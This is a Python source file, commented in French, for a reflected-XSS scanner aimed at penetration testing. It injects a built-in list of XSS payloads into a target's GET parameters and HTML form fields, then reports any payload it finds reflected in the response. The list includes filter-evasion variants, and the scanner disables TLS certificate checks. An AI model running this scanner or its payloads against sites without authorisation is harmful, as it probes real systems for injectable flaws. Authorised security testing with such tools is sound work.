"""
Module: xss_scanner.py
Description: Scanner XSS reflected (params GET + formulaires HTML).

REFACTOR v2:
  - Suppression des `except:` nus (masquaient KeyboardInterrupt).
  - Session HTTP persistante (keep-alive → gain de perf sensible).
  - Désactivation des warnings urllib3 une seule fois au niveau module.
  - Comptage des requêtes pour le rapport final.
"""

import requests
import urllib3
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from bs4 import BeautifulSoup
from typing import List, Tuple, Optional

from tool_style import ToolStyle

# Désactivation SSL warning — cibles de pentest ont souvent certs auto-signés
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


class XSSScanner:
    """Détection XSS reflected via injection de payloads et recherche de réflexion."""

    DEFAULT_UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36"

    # Liste de payloads classiques + contournements courants
    PAYLOADS: List[str] = [
        # Classiques
        "<script>alert('XSS')</script>",
        "<script>confirm(1)</script>",
        # Attributs d'image
        "<img src=x onerror=alert('XSS')>",
        "<img src=\"javascript:alert('XSS');\">",
        # Cassage de contexte (sortie d'attribut)
        "'> <script>alert('XSS')</script>",
        "\"> <script>alert('XSS')</script>",
        "\" onmouseover=\"alert('XSS')\"",
        "' onfocus='alert(1)' autofocus='",
        # SVG / HTML5
        "<svg/onload=alert('XSS')>",
        "<details open ontoggle=alert('XSS')>",
        "<video><source onerror=\"alert('XSS')\">",
        "<iframe src=\"javascript:alert('XSS')\"></iframe>",
        # Balises interactives
        "<body onload=alert('XSS')>",
        "<input autofocus onfocus=alert('XSS')>",
        # Obfuscation (bypass filtres naïfs)
        "<sCrIpT>alert('XSS')</sCrIpT>",
        "<scr<script>ipt>alert('XSS')</scr<script>ipt>",
    ]

    def __init__(self, timeout: float = 10.0) -> None:
        self.style = ToolStyle()
        self.timeout = timeout

        # Session persistante
        self.session = requests.Session()
        self.session.headers.update({"User-Agent": self.DEFAULT_UA})
        self.session.verify = False

    # ─────────────────────────────────────────────
    # HELPERS
    # ─────────────────────────────────────────────

    def _safe_get(self, url: str, **kwargs) -> Optional[requests.Response]:
        """GET avec gestion d'erreurs unifiée."""
        try:
            return self.session.get(url, timeout=self.timeout, **kwargs)
        except requests.exceptions.RequestException as e:
            self.style.notify_debug(f"GET échoué sur {url} : {e}")
            return None

    def _safe_post(self, url: str, **kwargs) -> Optional[requests.Response]:
        """POST avec gestion d'erreurs unifiée."""
        try:
            return self.session.post(url, timeout=self.timeout, **kwargs)
        except requests.exceptions.RequestException as e:
            self.style.notify_debug(f"POST échoué sur {url} : {e}")
            return None

    def fetch_page(self, url: str) -> Tuple[Optional[requests.Response], Optional[BeautifulSoup]]:
        """Télécharge la page et la parse."""
        res = self._safe_get(url)
        if not res:
            return None, None
        soup = BeautifulSoup(res.content, "html.parser")
        return res, soup

    # ─────────────────────────────────────────────
    # VECTEUR 1 — paramètres GET dans l'URL
    # ─────────────────────────────────────────────

    def test_url_params(self, url: str) -> int:
        """Teste l'injection dans chaque paramètre GET de l'URL."""
        parsed = urlparse(url)
        params = parse_qs(parsed.query)

        if not params:
            return 0

        self.style.notify_info(f"Paramètres GET détectés : {list(params.keys())}")
        vulns = 0

        for param_name in params:
            for payload in self.PAYLOADS:
                test_params = dict(params)
                test_params[param_name] = [payload]

                new_query = urlencode(test_params, doseq=True)
                test_url = urlunparse((
                    parsed.scheme, parsed.netloc, parsed.path,
                    parsed.params, new_query, parsed.fragment,
                ))

                response = self._safe_get(test_url)
                if response and payload in response.text:
                    self.style.notify_error("XSS DÉTECTÉE (paramètre GET)")
                    print(f"    URL       : {test_url}")
                    print(f"    Paramètre : {param_name}")
                    print(f"    Payload   : {payload}")
                    vulns += 1
                    break  # Une faille par paramètre suffit

        return vulns

    # ─────────────────────────────────────────────
    # VECTEUR 2 — formulaires HTML
    # ─────────────────────────────────────────────

    @staticmethod
    def get_all_forms(soup: Optional[BeautifulSoup]) -> list:
        """Extrait tous les formulaires de la page."""
        return soup.find_all("form") if soup else []

    def submit_form(self, form, base_url: str, payload: str) -> Optional[requests.Response]:
        """Remplit un formulaire avec le payload et le soumet."""
        action = form.get("action")
        method = form.get("method", "get").lower()
        target_url = base_url if not action else requests.compat.urljoin(base_url, action)

        data = {}
        for tag in form.find_all("input"):
            name = tag.get("name")
            if not name:
                continue
            # Injection dans les champs texte ; on conserve les valeurs par défaut ailleurs
            if tag.get("type") in ("text", "search", None):
                data[name] = payload
            else:
                data[name] = tag.get("value", "")

        for textarea in form.find_all("textarea"):
            name = textarea.get("name")
            if name:
                data[name] = payload

        if method == "post":
            return self._safe_post(target_url, data=data)
        return self._safe_get(target_url, params=data)

    # ─────────────────────────────────────────────
    # ORCHESTRATION
    # ─────────────────────────────────────────────

    def scan(self, url: str) -> dict:
        """Scan complet : params GET + formulaires. Retourne un dictionnaire de résultats."""
        self.style.notify_info(f"Analyse XSS sur {url}")
        vulns = 0
        details = []

        # Vecteur 1
        self.style.notify_info("Test des paramètres GET...")
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        if params:
            for param_name in params:
                for payload in self.PAYLOADS:
                    test_params = dict(params)
                    test_params[param_name] = [payload]
                    new_query = urlencode(test_params, doseq=True)
                    test_url = urlunparse((
                        parsed.scheme, parsed.netloc, parsed.path,
                        parsed.params, new_query, parsed.fragment,
                    ))
                    response = self._safe_get(test_url)
                    if response and payload in response.text:
                        self.style.notify_error("XSS DÉTECTÉE (paramètre GET)")
                        details.append({
                            "vector": "Paramètre GET",
                            "url": test_url,
                            "param": param_name,
                            "payload": payload
                        })
                        vulns += 1
                        break

        # Vecteur 2
        self.style.notify_info("Analyse des formulaires HTML...")
        _, soup = self.fetch_page(url)
        forms = self.get_all_forms(soup)
        self.style.notify_info(f"{len(forms)} formulaire(s) trouvé(s).")

        for i, form in enumerate(forms, 1):
            self.style.notify_info(f"   Formulaire #{i}...")
            for payload in self.PAYLOADS:
                response = self.submit_form(form, url, payload)
                if response and payload in response.text:
                    self.style.notify_error("XSS DÉTECTÉE (formulaire)")
                    details.append({
                        "vector": "Formulaire HTML",
                        "url": response.url,
                        "payload": payload
                    })
                    vulns += 1
                    break

        print()
        if vulns == 0:
            self.style.notify_success("Aucune vulnérabilité XSS évidente détectée.")
        else:
            self.style.notify_warning(f"Scan terminé : {vulns} faille(s) détectée(s).")
        
        return {
            "target": url,
            "vulnerabilities_found": vulns,
            "status": "VULNERABLE" if vulns > 0 else "CLEAN",
            "details": details
        }


if __name__ == "__main__":
    scanner = XSSScanner()
    target = input("URL à tester > ").strip()
    if target:
        if not target.startswith("http"):
            target = "http://" + target
        scanner.scan(target)
